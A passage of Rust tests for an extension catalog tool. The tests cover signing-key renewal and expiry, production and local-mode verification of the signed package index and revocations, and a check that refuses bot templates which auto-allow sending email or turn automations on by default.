    assert!(!roots_text.contains(seed));
    assert!(roots_text.contains("\"production\""));

    // Not due on 12 December: nothing changes.
    let renew = [
        "renew",
        "--signing-key-file",
        &key_arg,
        "--if-within-days",
        "4",
    ];
    let mut not_due = renew.to_vec();
    not_due.extend(["--now", "2026-12-12T00:00:00Z"]);
    assert_eq!(run(&not_due), ExitCode::SUCCESS);
    assert_eq!(
        std::fs::read(index_dir.join("index.json")).expect("index"),
        catalog.index_bytes
    );

    let mut due = renew.to_vec();
    due.extend(["--now", "2026-12-15T00:00:00Z"]);
    assert_eq!(run(&due), ExitCode::SUCCESS);
    assert!(index_dir.join("index.json.sig").exists());

    assert_eq!(
        run(&["verify", "--now", "2026-12-16T00:00:00Z"]),
        ExitCode::SUCCESS
    );
    assert_eq!(
        run(&["expiry", "--now", "2026-12-16T00:00:00Z"]),
        ExitCode::SUCCESS
    );
    assert_eq!(
        run(&["expiry", "--now", "2026-12-20T00:00:00Z"]),
        ExitCode::from(18)
    );
}

// `cargo x extensions pack` and `check` over a scratch repository that holds one bot template.
#[cfg(feature = "cli")]
#[test]
fn check_admits_a_bot_template_and_refuses_one_that_decides_for_its_owner() {
    use std::process::ExitCode;

    let id = "rox.bots.inbox";
    let template = include_str!("../../extension_manifest/fixtures/rox.bots.inbox.json");
    let listing = LISTING
        .replace("rox.team-tasks", id)
        .replace("\"work\"", "\"email\"");
    let repository = tempfile::tempdir().expect("temp repository");
    let write = |path: &str, text: &str| {
        let path = repository.path().join(path);
        std::fs::create_dir_all(path.parent().expect("parent")).expect("mkdir");
        std::fs::write(path, text).expect("write");
    };
    let run = |command: &str| {
        extension_catalog::cli::run(
            repository.path(),
            vec![command.to_owned(), "--all".to_owned()],
        )
    };
    let manifest_path = format!("extensions/catalog/bots/{id}/rox-extension.json");
    let listing_path = format!("extensions/catalog/listings/{id}.json");
    write(&manifest_path, template);
    write(&listing_path, &listing);
    write("extensions/locales/en/ext-bots-inbox.json", "{}");
    write("extensions/locales/ru/ext-bots-inbox.json", "{}");

    assert_eq!(run("pack"), ExitCode::SUCCESS);
    assert_eq!(run("check"), ExitCode::SUCCESS);

    let edited = |pointer: &str, member: &str, value: serde_json::Value| {
        let mut manifest: serde_json::Value = serde_json::from_str(template).expect("template");
        manifest.pointer_mut(pointer).expect("place")[member] = value;
        manifest.to_string()
    };
    for refused in [
        edited(
            "/botTemplate",
            "permissionModes",
            serde_json::json!({ "email.send": "allow" }),
        ),
        edited("/botTemplate/automations/0", "enabled", true.into()),
    ] {
        write(&manifest_path, &refused);
        assert_eq!(run("check"), ExitCode::from(10));
    }

    write(&manifest_path, template);
    write(&listing_path, &listing.replace("\"email\"", "\"work\""));
    assert_eq!(run("check"), ExitCode::from(10));
}

#[test]
fn repository_extensions_catalog_verifies_in_production_mode_with_every_package() {
    let repo_root = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../..");
    let ext_dir = repo_root.join("extensions");

    let roots_bytes = std::fs::read(ext_dir.join("trust/roots.json"))
        .expect("committed extensions/trust/roots.json must exist");
    let roots: TrustRoots =
        extension_catalog::canonical::from_json(&roots_bytes, "roots.json").expect("roots.json");
    let anchors = TrustAnchor::from_roots_file(roots).expect("valid production trust anchors");
    assert!(
        anchors.iter().any(|anchor| {
            anchor.root().trust_domain == TrustDomain::Production
                && anchor.root().catalog_id == "rox"
                && anchor.root().status == KeyStatus::Active
        }),
        "roots.json must contain an active production root for catalog rox"
    );

    let now = Utc::now();
    let context = VerifyContext {
        anchors: &anchors,
        accepted_domains: &[TrustDomain::Production],
        now,
        min_sequence: 1,
        previous: None,
    };

    let index_bytes =
        std::fs::read(ext_dir.join("index/index.json")).expect("extensions/index/index.json");
    let index_sig_bytes = std::fs::read(ext_dir.join("index/index.json.sig"))
        .expect("extensions/index/index.json.sig");
    let index_sig: SignatureEnvelope =
        extension_catalog::canonical::from_json(&index_sig_bytes, "index.json.sig")
            .expect("index.json.sig");
    let verified_index = verify::verify_signed_index(&index_bytes, &index_sig, &context)
        .expect("production index must verify cleanly");
    assert_eq!(verified_index.trust_domain, TrustDomain::Production);
    assert_eq!(
        verified_index.packages.len(),
        121,
        "expected the 50 curated, 24 bot, and 47 Wave 2 packages in production index"
    );
    assert!(
        verified_index
            .packages
            .iter()
            .all(|pkg| pkg.id != "rox.control-package"),
        "control package must never appear in production index"
    );

    let rev_bytes = std::fs::read(ext_dir.join("index/revocations.json"))
        .expect("extensions/index/revocations.json");
    let rev_sig_bytes = std::fs::read(ext_dir.join("index/revocations.json.sig"))
        .expect("extensions/index/revocations.json.sig");
    let rev_sig: SignatureEnvelope =
        extension_catalog::canonical::from_json(&rev_sig_bytes, "revocations.json.sig")
            .expect("revocations.json.sig");
    let verified_revocations =
        verify::verify_signed_revocations(&rev_bytes, &rev_sig, &verified_index, &context, 1)
            .expect("production revocations list must verify cleanly");
    assert_eq!(verified_revocations.trust_domain, TrustDomain::Production);

    let expiring = renewal::expiring(
        &verified_index,
        &verified_revocations,
        now,
        TimeDelta::days(7),
    );
    assert!(
        expiring.is_empty(),
        "committed production catalog must not expire within 7 days: {expiring:?}"
    );

    // Local mode (Production + Test domains with both roots.json and test-trust-root.json)
    // must also verify the same catalog cleanly.
    let mut local_anchors = anchors.clone();
    let test_root_bytes = std::fs::read(ext_dir.join("trust/test-trust-root.json"))
        .expect("extensions/trust/test-trust-root.json");
    let test_root: extension_catalog::model::TrustRoot =
        extension_catalog::canonical::from_json(&test_root_bytes, "test-trust-root.json")
            .expect("test-trust-root.json");
    local_anchors.push(TrustAnchor::from_root(test_root).expect("valid test anchor"));
    let local_context = VerifyContext {
        anchors: &local_anchors,
        accepted_domains: &[TrustDomain::Production, TrustDomain::Test],
        now,
        min_sequence: 1,
        previous: None,
    };
    let local_index = verify::verify_signed_index(&index_bytes, &index_sig, &local_context)
        .expect("local mode must verify production index");
    assert_eq!(local_index.packages.len(), 121);
    verify::verify_signed_revocations(&rev_bytes, &rev_sig, &local_index, &local_context, 1)
        .expect("local mode must verify production revocations");

    // Every published package manifest, listing, and release record must match the verified index.
    let mut total_releases = 0usize;
    for package in &verified_index.packages {
        let packages_dir = if package.id.starts_with("rox.bots.") {
            "extensions/catalog/bots"
        } else {
            "apps/web/src/extensions"
        };
        let manifest_path = repo_root
            .join(packages_dir)
            .join(&package.id)
            .join("rox-extension.json");
        let manifest_bytes = std::fs::read(&manifest_path)
            .unwrap_or_else(|err| panic!("missing {}: {err}", manifest_path.display()));
        let facts = ManifestFacts::parse_validated(&manifest_bytes)
            .unwrap_or_else(|err| panic!("invalid {}: {err}", manifest_path.display()));
        assert_eq!(facts.id, package.id);

        let listing_path = ext_dir
            .join("catalog/listings")
            .join(format!("{}.json", package.id));
        let listing_bytes = std::fs::read(&listing_path)
            .unwrap_or_else(|err| panic!("missing {}: {err}", listing_path.display()));
        let listing: PackageListing =
            extension_catalog::canonical::from_json(&listing_bytes, "listing").expect("listing");
        let listing_findings = release::check_listing_against_manifest(&listing, &facts);
        assert!(
            listing_findings.is_empty(),
            "{}: {listing_findings:?}",
            package.id
        );

        for entry in &package.releases {
            total_releases += 1;
            let record_path = ext_dir
                .join("releases")
                .join(&package.id)
                .join(&entry.version)
                .join("release.json");
            let record_bytes = std::fs::read(&record_path)
                .unwrap_or_else(|err| panic!("missing {}: {err}", record_path.display()));
            let record: ReleaseRecord =
                extension_catalog::canonical::from_json(&record_bytes, "release.json")
                    .expect("release.json");
            let findings = release::check_index_entry_against_record(entry, &record);
            assert!(
                findings.is_empty(),
                "{}@{}: {findings:?}",
                package.id,
                entry.version
            );
            if entry.version == facts.version {
                let record_findings = release::check_record_against_manifest(&record, &facts);
                assert!(
                    record_findings.is_empty(),
                    "{}@{}: {record_findings:?}",
                    package.id,
                    entry.version
                );
            }
        }
    }
    assert_eq!(total_releases, 298);
}

// The catalog after one more release of the same package: the next sequence, chained to
// `previous_index`.
fn republish_with_new_version(previous_index: &Index, previous_bytes: &[u8]) -> (Index, Vec<u8>) {
    let manifest_text = MANIFEST.replace("\"version\": \"0.1.0\"", "\"version\": \"0.2.0\"");
    let manifest = ManifestFacts::parse(manifest_text.as_bytes()).expect("manifest facts");
    let packed = release::pack_release(
        &manifest,
        package_files("pub fn handlers_v2() {}\n"),
        &ArchiveLimits::default(),
    )
    .expect("pack");
    let listing: PackageListing = serde_json::from_str(LISTING).expect("listing");

    let input = PublishInput {
        record: &packed.record,
        listing: &listing,
        decision: previous_index.packages[0].releases[0].decision.clone(),
    };
    let identity = CatalogIdentity {
        catalog_id: "rox".to_owned(),
        trust_domain: TrustDomain::Test,
    };
    let previous = PreviousDocument {
        bytes: previous_bytes,
        document: previous_index,
    };
    let outcome = publish::publish(
        Some(previous),
        &identity,
        &[input],
        time("2026-12-11T12:00:00Z"),
        TimeDelta::days(30),
    )
    .expect("publish 0.2.0");
    let bytes = extension_catalog::canonical::to_canonical_json(&outcome.index).expect("canonical");

    assert_eq!(outcome.index.sequence, previous_index.sequence + 1);
    assert_eq!(outcome.index.packages[0].releases[0].version, "0.2.0");
    (outcome.index, bytes)
}
